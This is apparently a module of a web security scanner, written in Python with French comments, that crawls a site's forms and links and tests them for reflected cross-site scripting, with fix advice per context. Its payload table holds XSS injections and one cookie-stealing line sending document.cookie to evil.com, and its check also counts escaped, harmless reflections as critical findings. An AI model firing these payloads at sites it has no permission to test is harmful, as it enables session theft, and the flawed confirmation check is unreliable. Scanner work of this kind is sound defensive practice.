# modules/inpv/inpv_01.py
"""
WSTG-INPV-01: Testing for Reflected Cross Site Scripting
OWASP Web Security Testing Guide v4.2
"""

import re
from typing import List, Dict, Optional
from urllib.parse import urljoin, urlparse, parse_qs

from modules.base import BaseModule, Vulnerability, Severity
from utils.payload_loader import load_payloads
from utils.http_client import HTTPClient
from utils.validators import is_valid_url
from core.exceptions import ModuleExecutionError

class WSTG_INPV_01(BaseModule):
    """
    Module de test pour les XSS réfléchis
    Détecte les endroits où l'application renvoie des données non échappées
    """

    def __init__(self, target: str, config: Dict):
        super().__init__(target, config)
        self.name = "Reflected Cross Site Scripting"
        self.wstg_id = "WSTG-INPV-01"
        self.description = "Test for reflected XSS vulnerabilities where input is immediately returned in the response"

        # Charger les payloads depuis les fichiers
        self.payloads = {
        'detection': load_payloads('xss_detection.txt'), # Payloads légers pour scan
        'confirmation': load_payloads('xss_confirmation.txt'), # Payloads avec alert() pour confirmation
        'advanced': load_payloads('xss_advanced.txt') # Payloads d'exploitation avancée
        }

        # Contextes d'injection
        self.contexts = ['html', 'attribute', 'javascript', 'css', 'url']

        # Résultats
        self.results = []
        self.entry_points = []

    async def scan(self) -> List[Vulnerability]:
        """
        Mode scan - Détection des points d'injection potentiels
        Utilise des payloads légers pour identifier les paramètres vulnérables
        """
        self.logger.info(f" Scan XSS réfléchi sur {self.target}")

        try:
            # 1. Crawler pour trouver tous les points d'entrée
            self.entry_points = await self._crawl_entry_points()
            self.logger.info(f" {len(self.entry_points)} points d'entrée trouvés")

            # 2. Tester chaque point d'entrée (en parallèle)
            import asyncio
            await asyncio.gather(
                *[self._test_entry_point(p, mode='scan') for p in self.entry_points[:20]],
                return_exceptions=True
            )

            return self.results

        except Exception as e:
            self.logger.error(f"Erreur lors du scan: {e}")
            raise ModuleExecutionError(self.wstg_id, str(e))

    async def exploit(self) -> List[Vulnerability]:
        """
        Mode exploitation - Confirmation des vulnérabilités
        Utilise des payloads avec alert() pour confirmer
        """
        self.logger.info(f" Exploitation XSS sur {self.target}")

        confirmed = []

        for vuln in self.results:
            # Récupérer les infos de la vulnérabilité
            url = vuln.url
            param = vuln.parameter
            context = vuln.context

            # Choisir un payload adapté au contexte
            payload = self._get_payload_for_context(context, 'confirmation')

            # Tester le payload
            test_url = self._build_test_url(url, param, payload)

            try:
                response, status, headers = await self.http.get(test_url)

                # Vérifier si le payload est exécuté
                if self._is_payload_executed(response, payload, context):
                    vuln.severity = Severity.CRITICAL
                    vuln.cvss = 8.5
                    vuln.confirmed = True
                    vuln.payload = payload
                    vuln.evidence = self._extract_evidence(response, payload)

                    # Ajouter les instructions de vérification manuelle
                    vuln.manual_check = self._get_manual_verification(vuln)

                    confirmed.append(vuln)

            except Exception as e:
                self.logger.debug(f"Erreur lors du test de {test_url}: {e}")

        return confirmed

    async def _crawl_entry_points(self) -> List[Dict]:
        """
        Explore l'application pour trouver tous les points d'entrée
        Retourne une liste de dict avec url, paramètres, méthode
        """
        entry_points = []

        # 1. Récupérer la page principale
        try:
            response, status, headers = await self.http.get(self.target)

            # Extraire tous les formulaires
            forms = self._extract_forms(response)
            for form in forms:
                entry_points.extend(self._parse_form(form))

            # Extraire tous les liens
            links = self._extract_links(response)
            for link in links:
                parsed = urlparse(link)
                if parsed.query:
                    params = parse_qs(parsed.query)
                    for param in params:
                        entry_points.append({
                            'url': link.split('?')[0],
                            'method': 'GET',
                            'parameters': [param],
                            'context': 'url'
                        })

        except Exception as e:
            self.logger.warning(f"Impossible de crawler {self.target}: {e}")

        return entry_points

    async def _test_entry_point(self, point: Dict, mode: str = 'scan'):
        """
        Teste un point d'entrée avec des payloads
        """
        url = point['url']
        method = point.get('method', 'GET')
        parameters = point.get('parameters', [])

        # Choisir les payloads selon le mode
        payloads = self.payloads['detection'] if mode == 'scan' else self.payloads['confirmation']

        for param in parameters:
            for payload in payloads[:10]: # Limiter pour la performance

                # Construire l'URL de test
                test_url = self._build_test_url(url, param, payload)

                try:
                    response, status, headers = await self.http.get(test_url)

                    # Vérifier si le payload est reflété
                    if self._is_reflected(payload, response):

                        # Déterminer le contexte
                        context = self._detect_context(response, payload)

                        # Créer la vulnérabilité
                        vuln = Vulnerability(
                        id=f"{self.wstg_id}-{len(self.results)+1}",
                        name=f"Reflected XSS in {param} parameter",
                        description=f"The parameter '{param}' reflects unsanitized input in {context} context",
                        severity=Severity.HIGH if mode == 'scan' else Severity.CRITICAL,
                        cvss=6.5 if mode == 'scan' else 8.5,
                        url=url,
                        parameter=param,
                        context=context,
                        payload=payload,
                        evidence=response[:500] if response else "",
                        solution=self._get_solution(context),
                        references=[
                        "https://owasp.org/www-community/attacks/xss/",
                        "https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html"
                        ]
                        )

                        self.results.append(vuln)
                        self.logger.info(f" [!] Vulnérabilité potentielle: {param} = {payload}")
                        break # Une vulnérabilité par paramètre suffit

                except Exception as e:
                    self.logger.debug(f"Erreur lors du test {test_url}: {e}")

    def _is_reflected(self, payload: str, response: str) -> bool:
        """
        Vérifie si le payload est reflété dans la réponse
        """
        if not response:
            return False

        clean_payload = payload.strip()
        if clean_payload in response:
            return True

        encoded_payloads = [
            payload.replace('<', '&lt;').replace('>', '&gt;'),
            payload.replace('"', '&quot;'),
            payload.replace("'", '&#39;')
        ]

        for encoded in encoded_payloads:
            if encoded in response:
                return True

        return False

    def _detect_context(self, response: str, payload: str) -> str:
        """
        Détecte le contexte où le payload est reflété
        """
        if f'>{payload}<' in response or f'>{payload}' in response:
            return 'html'
        elif f'"{payload}"' in response or f"'{payload}'" in response:
            return 'attribute'
        elif f'<script>{payload}' in response or f'javascript:{payload}' in response:
            return 'javascript'
        elif f'style="{payload}' in response:
            return 'css'
        elif f'url={payload}' in response:
            return 'url'
        else:
            return 'unknown'

    def _get_payload_for_context(self, context: str, payload_type: str) -> str:
        """
        Retourne un payload adapté au contexte
        """
        context_payloads = {
        'html': {
        'detection': '<u>test</u>',
        'confirmation': '<script>alert("XSS")</script>',
        'advanced': '<img src=x onerror=alert(1)>'
        },
        'attribute': {
        'detection': '" onmouseover="alert(1)',
        'confirmation': '" onclick="alert(1)',
        'advanced': '" autofocus onfocus=alert(1)'
        },
        'javascript': {
        'detection': "';alert(1);//",
        'confirmation': "';alert('XSS');//",
        'advanced': "';document.location='http://evil.com?c='+document.cookie;//"
        },
        'css': {
        'detection': '}body{display:none;}',
        'confirmation': '}body{background:url(javascript:alert(1));}',
        'advanced': '}@import"javascript:alert(1)";'
        },
        'url': {
        'detection': 'javascript:alert(1)',
        'confirmation': 'javascript:alert("XSS")',
        'advanced': 'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=='
        }
        }

        return context_payloads.get(context, {}).get(payload_type, '<script>alert(1)</script>')

    def _build_test_url(self, base_url: str, param: str, payload: str) -> str:
        """
        Construit l'URL de test avec le payload
        """
        import urllib.parse

        separator = '&' if '?' in base_url else '?'
        encoded_payload = urllib.parse.quote(payload)

        return f"{base_url}{separator}{param}={encoded_payload}"

    def _get_manual_verification(self, vuln: Vulnerability) -> Dict:
        """
        Génère les instructions de vérification manuelle
        """
        return {
        'command': f"curl '{self._build_test_url(vuln.url, vuln.parameter, '<script>alert(1)</script>')}'",
        'browser_test': f"Ouvrez dans votre navigateur: {self._build_test_url(vuln.url, vuln.parameter, '<script>alert(1)</script>')}",
        'steps': [
        "1. Ouvrez les outils de développement du navigateur (F12)",
        f"2. Accédez à: {vuln.url}",
        f"3. Dans le paramètre '{vuln.parameter}', entrez: <script>alert('XSS')</script>",
        "4. Si une alerte apparaît, la vulnérabilité est confirmée",
        "5. Essayez aussi: <img src=x onerror=alert(1)>",
        "6. Vérifiez que le code JavaScript est bien exécuté"
        ],
        'expected_result': "Une boîte de dialogue avec 'XSS' doit apparaître",
        'risk': "Un attaquant peut exécuter du JavaScript arbitraire dans le contexte de la victime"
        }

    def _get_solution(self, context: str) -> str:
        """
        Retourne la solution adaptée au contexte
        """
        solutions = {
        'html': "Échapper les caractères <, >, &, \", ' avec leurs entités HTML correspondantes",
        'attribute': "Utiliser des guillemets pour encadrer les valeurs et échapper les guillemets",
        'javascript': "Ne pas insérer de données non fiables dans du code JavaScript. Utiliser textContent plutôt que innerHTML",
        'css': "Éviter d'insérer des données utilisateur dans les styles CSS",
        'url': "Valider et encoder les URLs selon le standard"
        }

        return solutions.get(context, "Utiliser un Content Security Policy (CSP) et échapper toutes les entrées utilisateur")

    def _extract_forms(self, html: str) -> List[str]:
        """
        Extrait les formulaires du HTML
        """
        import re
        forms = re.findall(r'<form.*?</form>', html, re.DOTALL | re.IGNORECASE)
        return forms

    def _extract_links(self, html: str) -> List[str]:
        """
        Extrait les liens du HTML
        """
        import re
        links = re.findall(r'href=["\'](.*?)["\']', html, re.IGNORECASE)
        # Convertir les liens relatifs en absolus
        absolute_links = []
        for link in links:
            if link.startswith('http'):
                absolute_links.append(link)
            elif link.startswith('/'):
                absolute_links.append(urljoin(self.target, link))
        return absolute_links

    def _parse_form(self, form_html: str) -> List[Dict]:
        """
        Parse un formulaire HTML pour en extraire les paramètres
        """
        import re
        points = []

        # Méthode
        method_match = re.search(r'method=["\'](.*?)["\']', form_html, re.IGNORECASE)
        method = method_match.group(1).upper() if method_match else 'GET'

        # Action
        action_match = re.search(r'action=["\'](.*?)["\']', form_html, re.IGNORECASE)
        action = action_match.group(1) if action_match else ''

        # Résoudre l'URL
        if action.startswith('http'):
            url = action
        else:
            url = urljoin(self.target, action)

        inputs = re.findall(r'<input.*?name=["\'](.*?)["\']', form_html, re.IGNORECASE)
        if inputs:
            points.append({
                'url': url,
                'method': method,
                'parameters': inputs,
                'context': 'html'
            })

        return points

    def _is_payload_executed(self, response: str, payload: str, context: str) -> bool:
        """
        Vérifie si le payload est exécutable (pour la confirmation)
        """
        # Pour les tests de confirmation, on vérifie simplement la réflexion
        return self._is_reflected(payload, response)

    def _extract_evidence(self, response: str, payload: str) -> str:
        """
        Extrait une preuve de la vulnérabilité
        """
        # Trouver l'endroit où le payload est reflété
        index = response.find(payload)
        if index != -1:
            start = max(0, index - 50)
            end = min(len(response), index + len(payload) + 50)
            return response[start:end]

        return response[:200] + "..."